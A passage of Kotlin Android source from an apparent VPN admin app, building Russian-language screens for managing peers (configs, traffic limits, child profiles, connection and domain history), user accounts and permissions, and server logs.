        val footer = ArrayList<String>()
        footer.add("↓ ${fmtBytes(peer.optLong("transferRx", 0L))} · ↑ ${fmtBytes(peer.optLong("transferTx", 0L))}")
        footer.add("Handshake: ${ageText(handshake)}")
        val limit = peer.optLong("limitBytes", 0L)
        if (limit > 0) footer.add("Лимит: ${fmtBytes(limit)}")
        if (summary == null) footer.add("Нет статистики трафика")
        box.addView(textView(footer.joinToString("   "), 11f, pal.textSecondary).apply { setPadding(0, dp(8), 0, 0) })

        if (canManage) {
            box.addView(peerActionsRow(peer, enabled, profile))
            if (expandedPeers.contains(publicKey)) {
                box.addView(peerHistoryBlock(publicKey))
            }
        }

        return box
    }

    private fun peerActionsRow(peer: JSONObject, enabled: Boolean, profile: String): View {
        val row1 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(10) }
        }
        row1.addView(actionButton("Конфиг") { showPeerConfig(peer) }, actionParams(true))
        row1.addView(actionButton("Имя") { showRenameDialog(peer) }, actionParams(true))
        row1.addView(
            actionButton(if (enabled) "Отключить" else "Включить") {
                runPeerAction { FasonAccount.setPeerEnabled(this, peer.optString("publicKey"), !enabled) }
            },
            actionParams(false)
        )

        val row2 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(6) }
        }
        val nextProfile = if (profile == "child") "adult" else "child"
        row2.addView(
            actionButton(if (profile == "child") "Профиль: детский" else "Профиль: взрослый") {
                runPeerAction { FasonAccount.setPeerProfile(this, peer.optString("publicKey"), nextProfile) }
            },
            actionParams(true)
        )
        row2.addView(
            actionButton(if (expandedPeers.contains(peer.optString("publicKey"))) "Скрыть" else "История") {
                togglePeerHistory(peer.optString("publicKey"))
            },
            actionParams(true)
        )
        row2.addView(actionButton("Удалить") { confirmDeletePeer(peer) }, actionParams(false))

        return LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            addView(row1)
            addView(row2)
        }
    }

    private fun actionParams(withMargin: Boolean): LinearLayout.LayoutParams =
        LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply {
            if (withMargin) marginEnd = dp(6)
        }

    private fun actionButton(label: String, onClick: () -> Unit): MaterialButton =
        smallButton(label, onClick).apply {
            textSize = 11f
            setPadding(dp(4), 0, dp(4), 0)
            minHeight = dp(32)
        }

    private fun interfaceNamesOf(interfaces: JSONArray): List<String> = buildList {
        for (i in 0 until interfaces.length()) add(interfaces.optString(i))
    }

    private fun runPeerAction(action: () -> JSONObject) {
        lifecycleScope.launch {
            try {
                withContext(Dispatchers.IO) { action() }
                loadVpnPanel()
            } catch (e: Throwable) {
                Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun showPeerConfig(peer: JSONObject) {
        lifecycleScope.launch {
            try {
                val config = withContext(Dispatchers.IO) {
                    FasonAccount.fetchPeerConfig(this@AccountActivity, peer.optString("publicKey"))
                }
                if (config.isEmpty()) {
                    Toast.makeText(this@AccountActivity, "Конфиг не сохранён на сервере", Toast.LENGTH_LONG).show()
                } else {
                    showConfigDialog("Конфиг: ${peerLabel(peer)}", config)
                }
            } catch (e: Throwable) {
                Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun showConfigDialog(title: String, config: String) {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(8), dp(20), 0)
        }
        box.addView(textView(config, 11f, pal.textPrimary).apply { typeface = Typeface.MONOSPACE })
        AlertDialog.Builder(this)
            .setTitle(title)
            .setView(box)
            .setPositiveButton("Копировать") { _, _ ->
                val manager = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                manager.setPrimaryClip(ClipData.newPlainText("vpn-config", config))
                Toast.makeText(this, "Конфиг скопирован", Toast.LENGTH_SHORT).show()
            }
            .setNegativeButton("Закрыть", null)
            .show()
    }

    private fun showRenameDialog(peer: JSONObject) {
        val input = EditText(this).apply {
            setText(peer.optString("name"))
            hint = "Имя пира"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val box = LinearLayout(this).apply { setPadding(dp(20), dp(8), dp(20), 0) }
        box.addView(input)
        AlertDialog.Builder(this)
            .setTitle("Переименовать пир")
            .setView(box)
            .setPositiveButton("Сохранить") { _, _ ->
                val name = input.text.toString().trim()
                if (name.isEmpty()) {
                    Toast.makeText(this, "Введите имя", Toast.LENGTH_SHORT).show()
                } else {
                    runPeerAction { FasonAccount.renamePeer(this, peer.optString("publicKey"), name) }
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun confirmDeletePeer(peer: JSONObject) {
        AlertDialog.Builder(this)
            .setTitle("Удалить пир?")
            .setMessage("${peerLabel(peer)} будет удалён с VPN-сервера.")
            .setPositiveButton("Удалить") { _, _ ->
                runPeerAction { FasonAccount.removePeer(this, peer.optString("publicKey")) }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun showCreatePeerDialog(interfaces: List<String>) {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(8), dp(20), 0)
        }
        val nameField = EditText(this).apply {
            hint = "Имя (например, Phone)"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val interfaceField = EditText(this).apply {
            setText(interfaces.firstOrNull() ?: "awg0")
            hint = "Интерфейс"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val limitField = EditText(this).apply {
            setText("0")
            hint = "Лимит, GB (0 — без лимита)"
            inputType = InputType.TYPE_CLASS_NUMBER or InputType.TYPE_NUMBER_FLAG_DECIMAL
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val childCheck = CheckBox(this).apply {
            text = "Детский профиль (child)"
            textSize = 13f
            setTextColor(pal.textPrimary)
            buttonTintList = ColorStateList.valueOf(pal.accent)
        }
        box.addView(nameField)
        box.addView(interfaceField)
        box.addView(limitField)
        box.addView(childCheck)
        AlertDialog.Builder(this)
            .setTitle("Новый пир")
            .setView(box)
            .setPositiveButton("Создать") { _, _ ->
                val name = nameField.text.toString().trim()
                val iface = interfaceField.text.toString().trim().ifEmpty { interfaces.firstOrNull() ?: "awg0" }
                val limitGb = limitField.text.toString().trim().replace(',', '.').toDoubleOrNull() ?: 0.0
                val profile = if (childCheck.isChecked) "child" else "adult"
                lifecycleScope.launch {
                    try {
                        val created = withContext(Dispatchers.IO) {
                            FasonAccount.createPeer(this@AccountActivity, name, iface, limitGb, profile)
                        }
                        val config = created.optString("config")
                        val address = created.optString("address")
                        if (config.isNotEmpty()) {
                            showConfigDialog("Пир создан: ${address.ifEmpty { name }}", config)
                        } else {
                            Toast.makeText(this@AccountActivity, "Пир создан", Toast.LENGTH_SHORT).show()
                        }
                        loadVpnPanel()
                    } catch (e: Throwable) {
                        Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
                    }
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun togglePeerHistory(publicKey: String) {
        if (expandedPeers.contains(publicKey)) {
            expandedPeers.remove(publicKey)
            vpnData?.let { renderVpnPanel(it) }
            return
        }
        expandedPeers.add(publicKey)
        lifecycleScope.launch {
            try {
                val history = withContext(Dispatchers.IO) { FasonAccount.fetchPeerHistory(this@AccountActivity, publicKey) }
                peerHistory[publicKey] = history
            } catch (e: Throwable) {
                peerHistory.remove(publicKey)
            }
            try {
                val activity = withContext(Dispatchers.IO) { FasonAccount.fetchPeerActivity(this@AccountActivity, publicKey) }
                peerActivity[publicKey] = activity
            } catch (e: Throwable) {
                peerActivity.remove(publicKey)
            }
            vpnData?.let { renderVpnPanel(it) }
        }
    }

    private fun peerHistoryBlock(publicKey: String): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(10), dp(8), dp(10), dp(8))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(10).toFloat()
                setColor(pal.card)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        val history = peerHistory[publicKey]
        val activity = peerActivity[publicKey]
        box.addView(textView("История подключений", 12f, pal.textPrimary, bold = true))
        if (history == null) {
            box.addView(textView("Загрузка...", 11f, pal.textSecondary))
        } else {
            val samples = history.optJSONArray("samples") ?: JSONArray()
            box.addView(
                textView(
                    "Сэмплов: ${samples.length()} · IP-смен: ${history.optInt("ipChanges", 0)} · первый: ${history.optString("firstIp").ifEmpty { "—" }} · последний: ${history.optString("lastIp").ifEmpty { "—" }}",
                    11f,
                    pal.textSecondary
                )
            )
            val last = samples.optJSONObject(samples.length() - 1)
            if (last != null) {
                box.addView(
                    textView(
                        "Последний: ${last.optString("ip").ifEmpty { "—" }} · ${last.optString("ts")} · онлайн: ${last.optInt("online", 0)}",
                        11f,
                        pal.textSecondary
                    )
                )
            }
        }
        box.addView(textView("Активность доменов (30 дн)", 12f, pal.textPrimary, bold = true).apply { setPadding(0, dp(6), 0, 0) })
        if (activity == null) {
            box.addView(textView("Загрузка...", 11f, pal.textSecondary))
        } else {
            val domains = activity.optJSONArray("domains") ?: JSONArray()
            box.addView(textView("Всего доменов: ${activity.optInt("totalDomains", 0)}", 11f, pal.textSecondary))
            for (i in 0 until Math.min(5, domains.length())) {
                val domain = domains.optJSONObject(i) ?: continue
                box.addView(
                    textView(
                        "${domain.optString("domain")} — ${domain.optInt("hits", 0)} хитов",
                        11f,
                        pal.textSecondary
                    )
                )
            }
        }
        return box
    }

    private fun metricTile(label: String, value: String): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(8), dp(6), dp(8), dp(6))
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(10).toFloat()
                setColor(pal.card)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        box.addView(textView(label, 10f, pal.textSecondary))
        box.addView(textView(value, 13f, pal.textPrimary, bold = true))
        return box
    }

    private fun progressBar(pct: Int): ProgressBar =
        ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            progress = pct
            progressTintList = ColorStateList.valueOf(pal.enabledText)
            progressBackgroundTintList = ColorStateList.valueOf(pal.cardStroke)
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                dp(8)
            ).apply { topMargin = dp(6) }
        }

    private fun smallButton(label: String, onClick: () -> Unit): MaterialButton =
        MaterialButton(this).apply {
            text = label
            isAllCaps = false
            textSize = 12f
            cornerRadius = dp(12)
            backgroundTintList = ColorStateList.valueOf(pal.chipBg)
            setTextColor(pal.textPrimary)
            strokeColor = ColorStateList.valueOf(pal.cardStroke)
            strokeWidth = dp(1)
            insetTop = 0
            insetBottom = 0
            minWidth = 0
            minHeight = dp(34)
            setPadding(dp(12), 0, dp(12), 0)
            setOnClickListener { onClick() }
        }

    private fun renderVpnError(message: String) {
        vpnContainer.removeAllViews()
        vpnContainer.addView(textView("VPN Panel", 17f, pal.textPrimary, bold = true))
        vpnContainer.addView(textView("Не удалось загрузить VPN Panel", 15f, pal.textPrimary, bold = true))
        vpnContainer.addView(textView(message, 12f, pal.textSecondary))
        vpnContainer.addView(secondaryButton(VIEW_VPN_REFRESH, "Повторить") { loadVpnPanel() })
    }

    private fun peerLabel(peer: JSONObject): String {
        val name = peer.optString("name")
        if (name.isNotEmpty()) return name
        val address = peer.optString("address")
        if (address.isNotEmpty()) return address
        return shortKey(peer.optString("publicKey"))
    }

    private fun shortKey(key: String): String =
        if (key.length > 18) "${key.take(10)}…${key.takeLast(6)}" else key

    private fun periodBytes(period: JSONObject?): Long =
        (period?.optLong("rxBytes", 0L) ?: 0L) + (period?.optLong("txBytes", 0L) ?: 0L)

    private fun parseTime(value: String?): Long {
        if (value.isNullOrEmpty()) return 0L
        val numeric = value.toLongOrNull()
        if (numeric != null) return if (numeric < 1_000_000_000_000L) numeric * 1000L else numeric
        for (pattern in listOf("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", "yyyy-MM-dd'T'HH:mm:ss'Z'")) {
            val parsed = runCatching {
                SimpleDateFormat(pattern, Locale.US)
                    .apply { timeZone = TimeZone.getTimeZone("UTC") }
                    .parse(value)?.time
            }.getOrNull()
            if (parsed != null) return parsed
        }
        return 0L
    }

    private fun ageText(millis: Long): String {
        if (millis <= 0) return "—"
        val diff = Math.max(0L, System.currentTimeMillis() - millis)
        val minutes = diff / 60000
        return when {
            minutes < 1 -> "только что"
            minutes < 60 -> "${minutes}м назад"
            minutes < 1440 -> "${minutes / 60}ч назад"
            else -> "${minutes / 1440}д назад"
        }
    }

    private fun fmtBytes(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val exp = Math.min((Math.log(bytes.toDouble()) / Math.log(1024.0)).toInt(), units.size - 1)
        val value = bytes / Math.pow(1024.0, exp.toDouble())
        val text = if (value >= 10 || exp == 0) Math.round(value * 10) / 10.0 else Math.round(value * 100) / 100.0
        return "$text ${units[exp]}"
    }

    private fun fmtDuration(seconds: Long): String {
        if (seconds <= 0) return "0м"
        val days = seconds / 86400
        val hours = (seconds % 86400) / 3600
        val minutes = (seconds % 3600) / 60
        return when {
            days > 0 -> "${days}д ${hours}ч"
            hours > 0 -> "${hours}ч ${minutes}м"
            else -> "${minutes}м"
        }
    }

    // ---- Admin: users ----

    private fun renderAdminError(container: LinearLayout, title: String, message: String, retry: () -> Unit) {
        container.removeAllViews()
        container.addView(textView(title, 17f, pal.textPrimary, bold = true))
        container.addView(textView("Не удалось загрузить раздел", 13f, pal.textSecondary))
        container.addView(textView(message, 12f, pal.textSecondary))
        container.addView(secondaryButton(View.generateViewId(), "Повторить") { retry() })
    }

    private fun runAdminAction(reload: () -> Unit, action: () -> JSONObject) {
        lifecycleScope.launch {
            try {
                withContext(Dispatchers.IO) { action() }
                reload()
            } catch (e: Throwable) {
                Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun formatDateTime(iso: String?): String {
        val millis = parseTime(iso)
        if (millis <= 0) return "—"
        return SimpleDateFormat("dd.MM.yyyy HH:mm", Locale.US).format(Date(millis))
    }

    private fun loadUsers() {
        usersContainer.removeAllViews()
        usersContainer.addView(textView("Загрузка пользователей...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                val result = withContext(Dispatchers.IO) {
                    val users = FasonAccount.fetchUsers(this@AccountActivity)
                    val schema = runCatching { FasonAccount.fetchPermissionsSchema(this@AccountActivity) }.getOrNull()
                    users to schema
                }
                usersData = result.first
                permissionsSchema = result.second
                renderUsers()
            } catch (e: Throwable) {
                renderAdminError(usersContainer, "Пользователи", e.message ?: "неизвестная ошибка") { loadUsers() }
            }
        }
    }

    private fun renderUsers() {
        val users = usersData ?: return
        usersContainer.removeAllViews()
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        header.addView(
            textView("Пользователи (${users.length()})", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        header.addView(smallButton("Создать") { showCreateUserDialog() })
        header.addView(smallButton("Обновить") { loadUsers() })
        usersContainer.addView(header)
        usersContainer.addView(textView("Аккаунты, роли, права и 2FA", 12f, pal.textSecondary))
        for (i in 0 until users.length()) {
            val user = users.optJSONObject(i) ?: continue
            usersContainer.addView(userCard(user))
        }
    }

    private fun userCard(user: JSONObject): View {
        val id = user.optString("id")
        val username = user.optString("username")
        val role = user.optString("role", "user")
        val perms = user.optJSONArray("permissions") ?: JSONArray()
        val banned = user.optBoolean("banned", false)

        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), dp(12), dp(12), dp(12))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(14).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        val titleRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        titleRow.addView(
            textView(username, 14f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        titleRow.addView(
            badge(
                if (role == "admin") "Админ" else "Пользователь",
                if (role == "admin") pal.accent else pal.badgeBg,
                if (role == "admin") pal.onAccent else pal.badgeText
            )
        )
        if (banned) {
            titleRow.addView(
                badge("Заблокирован", pal.disabledBg, pal.disabledText),
                LinearLayout.LayoutParams(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                    marginStart = dp(6)
                }
            )
        }
        box.addView(titleRow)
        box.addView(textView(user.optString("email").ifEmpty { "—" }, 11f, pal.textSecondary))
        box.addView(textView("Создан: ${formatDateTime(user.optString("createdAt"))} · Вход: ${formatDateTime(user.optString("lastLogin"))}", 11f, pal.textSecondary))
        box.addView(textView("Права: ${perms.length()}", 11f, pal.textSecondary))
        val sub = user.optJSONObject("subscription")
        if (sub != null) {
            val days = if (sub.isNull("daysRemaining")) null else sub.optInt("daysRemaining")
            val label = sub.optString("statusLabel").ifEmpty { sub.optString("status") }
            box.addView(textView("Подписка: $label${if (days != null) " · осталось $days дн." else ""}", 11f, pal.textSecondary))
        }

        val row1 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(10), 0, 0)
        }
        row1.addView(
            actionButton(if (role == "admin") "Сделать user" else "Сделать админом") {
                runAdminAction({ loadUsers() }) {
                    FasonAccount.updateUser(this, id, JSONObject().put("role", if (role == "admin") "user" else "admin"))
                }
            },
            actionParams(true)
        )
        row1.addView(actionButton("Права") { showPermissionsDialog(user) }, actionParams(true))
        row1.addView(actionButton("Пароль") { showResetPasswordDialog(user) }, actionParams(false))

        val row2 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(6), 0, 0)
        }
        row2.addView(actionButton("Секрет") { showUserSecretDialog(user) }, actionParams(true))
        row2.addView(actionButton("Удалить") { confirmDeleteUser(user) }, actionParams(true))
        row2.addView(View(this), actionParams(false))

        box.addView(row1)
        box.addView(row2)
        return box
    }

    private fun showPermissionsDialog(user: JSONObject) {
        val current = HashSet<String>()
        val arr = user.optJSONArray("permissions") ?: JSONArray()
        for (i in 0 until arr.length()) current.add(arr.optString(i))

        val list = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(8), dp(20), dp(8))
        }
        val checks = LinkedHashMap<String, CheckBox>()
        fun addPermission(key: String, label: String) {
            val check = CheckBox(this).apply {
                text = label.ifEmpty { key }
                textSize = 13f
                setTextColor(pal.textPrimary)
                isChecked = current.contains(key)
                buttonTintList = ColorStateList.valueOf(pal.accent)
            }
            checks[key] = check
            list.addView(check)
        }
        val groups = permissionsSchema?.optJSONArray("groups")
        if (groups != null) {
            for (gi in 0 until groups.length()) {
                val group = groups.optJSONObject(gi) ?: continue
                list.addView(
                    textView(group.optString("label"), 12f, pal.textSecondary, bold = true).apply {
                        setPadding(0, dp(8), 0, dp(2))
                    }
                )
                val perms = group.optJSONArray("permissions") ?: continue
                for (pi in 0 until perms.length()) {
                    val perm = perms.optJSONObject(pi) ?: continue
                    addPermission(perm.optString("key"), perm.optString("label"))
                }
            }
        } else {
            val all = permissionsSchema?.optJSONArray("permissions") ?: JSONArray()
            for (i in 0 until all.length()) {
                val key = all.optString(i)
                addPermission(key, key)
            }
        }
        val scroll = ScrollView(this).apply { addView(list) }
        AlertDialog.Builder(this)
            .setTitle("Права: ${user.optString("username")}")
            .setView(scroll)
            .setPositiveButton("Сохранить") { _, _ ->
                val selected = checks.filterValues { it.isChecked }.keys.toList()
                runAdminAction({ loadUsers() }) {
                    FasonAccount.updateUserPermissions(this, user.optString("id"), selected)
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun showResetPasswordDialog(user: JSONObject) {
        val input = EditText(this).apply {
            hint = "Новый пароль (мин. 8 символов)"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val box = LinearLayout(this).apply { setPadding(dp(20), dp(8), dp(20), 0) }
        box.addView(input)
        AlertDialog.Builder(this)
            .setTitle("Сброс пароля: ${user.optString("username")}")
            .setView(box)
            .setPositiveButton("Сохранить") { _, _ ->
                val password = input.text.toString()
                if (password.length < 8) {
                    Toast.makeText(this, "Пароль должен быть не короче 8 символов", Toast.LENGTH_LONG).show()
                } else {
                    runAdminAction({ loadUsers() }) {
                        FasonAccount.resetUserPassword(this, user.optString("id"), password)
                    }
                    Toast.makeText(this, "Пароль обновлён", Toast.LENGTH_SHORT).show()
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun showUserSecretDialog(user: JSONObject) {
        val id = user.optString("id")
        lifecycleScope.launch {
            try {
                val secret = withContext(Dispatchers.IO) { FasonAccount.getUserSecret(this@AccountActivity, id) }
                showSecretDialog(user, id, secret)
            } catch (e: Throwable) {
                Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun showSecretDialog(user: JSONObject, id: String, secret: String) {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(8), dp(20), 0)
        }
        box.addView(textView(secret.ifEmpty { "—" }, 12f, pal.textPrimary).apply { typeface = Typeface.MONOSPACE })
        AlertDialog.Builder(this)
            .setTitle("Device secret: ${user.optString("username")}")
            .setView(box)
            .setPositiveButton("Копировать") { _, _ ->
                val manager = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                manager.setPrimaryClip(ClipData.newPlainText("device-secret", secret))
                Toast.makeText(this, "Секрет скопирован", Toast.LENGTH_SHORT).show()
            }
            .setNeutralButton("Перегенерировать") { _, _ ->
                lifecycleScope.launch {
                    try {
                        val fresh = withContext(Dispatchers.IO) { FasonAccount.regenerateUserSecret(this@AccountActivity, id) }
                        showSecretDialog(user, id, fresh)
                    } catch (e: Throwable) {
                        Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
                    }
                }
            }
            .setNegativeButton("Закрыть", null)
            .show()
    }

    private fun showCreateUserDialog() {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(8), dp(20), 0)
        }
        val usernameField = EditText(this).apply {
            hint = "Логин"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val emailField = EditText(this).apply {
            hint = "Email"
            setSingleLine(true)
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_EMAIL_ADDRESS
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val passwordField = EditText(this).apply {
            hint = "Пароль (мин. 8 символов)"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val daysField = EditText(this).apply {
            hint = "Срок действия, дней (необязательно)"
            setSingleLine(true)
            inputType = InputType.TYPE_CLASS_NUMBER
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val adminCheck = CheckBox(this).apply {
            text = "Администратор"
            textSize = 13f
            setTextColor(pal.textPrimary)
            buttonTintList = ColorStateList.valueOf(pal.accent)
        }
        listOf(usernameField, emailField, passwordField, daysField, adminCheck).forEach { box.addView(it) }
        AlertDialog.Builder(this)
            .setTitle("Новый пользователь")
            .setView(box)
            .setPositiveButton("Создать") { _, _ ->
                val username = usernameField.text.toString().trim()
                val email = emailField.text.toString().trim()
                val password = passwordField.text.toString()
                val days = daysField.text.toString().trim().toIntOrNull()
                val role = if (adminCheck.isChecked) "admin" else "user"
                if (username.length < 3 || email.isEmpty() || password.length < 8) {
                    Toast.makeText(this, "Проверьте поля: логин ≥ 3, email, пароль ≥ 8", Toast.LENGTH_LONG).show()
                } else {
                    runAdminAction({ loadUsers() }) {
                        FasonAccount.createUser(this, username, email, password, role, null, days)
                    }
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun confirmDeleteUser(user: JSONObject) {
        AlertDialog.Builder(this)
            .setTitle("Удалить пользователя?")
            .setMessage("${user.optString("username")} и все его данные будут удалены.")
            .setPositiveButton("Удалить") { _, _ ->
                runAdminAction({ loadUsers() }) {
                    FasonAccount.deleteUser(this, user.optString("id"))
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    // ---- Admin: logs ----

    private fun loadLogs() {
        logsContainer.removeAllViews()
        logsContainer.addView(textView("Загрузка логов...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                val result = withContext(Dispatchers.IO) {
                    val logs = FasonAccount.fetchLogs(
                        this@AccountActivity,
                        logsType,
                        null,
                        logsSearch.ifEmpty { null },
                        100,
                        0
                    )
                    val stats = runCatching { FasonAccount.fetchLogStats(this@AccountActivity) }.getOrNull()
                    logs to stats
                }
                logsData = result.first
                logsStats = result.second
                renderLogs()
            } catch (e: Throwable) {
                renderAdminError(logsContainer, "Логи", e.message ?: "неизвестная ошибка") { loadLogs() }
            }
        }
    }

    private fun renderLogs() {
        val data = logsData ?: return
        logsContainer.removeAllViews()
        val rows = data.optJSONArray("data") ?: data.optJSONArray("logs") ?: JSONArray()
        val stats = logsStats

        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        header.addView(
            textView("Логи (${rows.length()})", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        if (FasonAccount.hasPermission(this, "logs:clear")) {
            header.addView(smallButton("Очистить") { confirmClearLogs() })
        }
        header.addView(smallButton("Обновить") { loadLogs() })
        logsContainer.addView(header)
        logsContainer.addView(textView("Журнал действий сервера", 12f, pal.textSecondary))

        if (stats != null) {
            val tiles = listOf(
                Triple("Всего", stats.optInt("total").toString(), null),
                Triple("Сегодня", stats.optInt("today").toString(), null),
                Triple("За час", stats.optInt("lastHour").toString(), null),
                Triple("Ошибки", stats.optInt("errors").toString(), null),
                Triple("Предупреждения", stats.optInt("warnings").toString(), null),
                Triple("Подключения", stats.optInt("connections").toString(), null)
            )
            addGridTo(logsContainer, tiles)
        }

        val searchRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
        }
        val searchField = EditText(this).apply {
            hint = "Поиск по сообщению"
            setText(logsSearch)
            setSingleLine(true)
            textSize = 13f
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        searchRow.addView(searchField)
        searchRow.addView(smallButton("Найти") {
            logsSearch = searchField.text.toString().trim()
            loadLogs()
        })
        logsContainer.addView(searchRow)

        val typeRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(6) }
        }
        val types = ArrayList<String>()
        types.add("")
        val byType = stats?.optJSONArray("byType")
        if (byType != null) {
            for (i in 0 until byType.length()) {
                val entry = byType.optJSONObject(i) ?: continue
                val type = entry.optString("type")
                if (type.isNotEmpty() && !types.contains(type)) types.add(type)
            }
        }
        if (types.size == 1) types.addAll(listOf("INFO", "WARNING", "ERROR"))
        for ((index, type) in types.withIndex()) {
            val label = if (type.isEmpty()) "Все" else type
            val active = (logsType ?: "") == type
            typeRow.addView(
                actionButton(label) {
                    logsType = if (type.isEmpty()) null else type
                    loadLogs()
                }.apply {
                    if (active) backgroundTintList = ColorStateList.valueOf(pal.accent)
                    if (active) setTextColor(pal.onAccent)
                },
                actionParams(index < types.size - 1)
            )
        }
        logsContainer.addView(typeRow)

        if (rows.length() == 0) {
            logsContainer.addView(textView("Записей нет", 12f, pal.textSecondary).apply { setPadding(0, dp(8), 0, 0) })
        } else {
            for (i in 0 until rows.length()) {
                val entry = rows.optJSONObject(i) ?: continue
                logsContainer.addView(logEntryRow(entry))
            }
        }
    }

    private fun logEntryRow(entry: JSONObject): View {
        val type = entry.optString("type", "info").uppercase(Locale.US)
        val category = entry.optString("category")
        val message = entry.optString("message")
        val details = entry.optString("details")
        val createdAt = entry.optString("createdAt", entry.optString("created_at"))

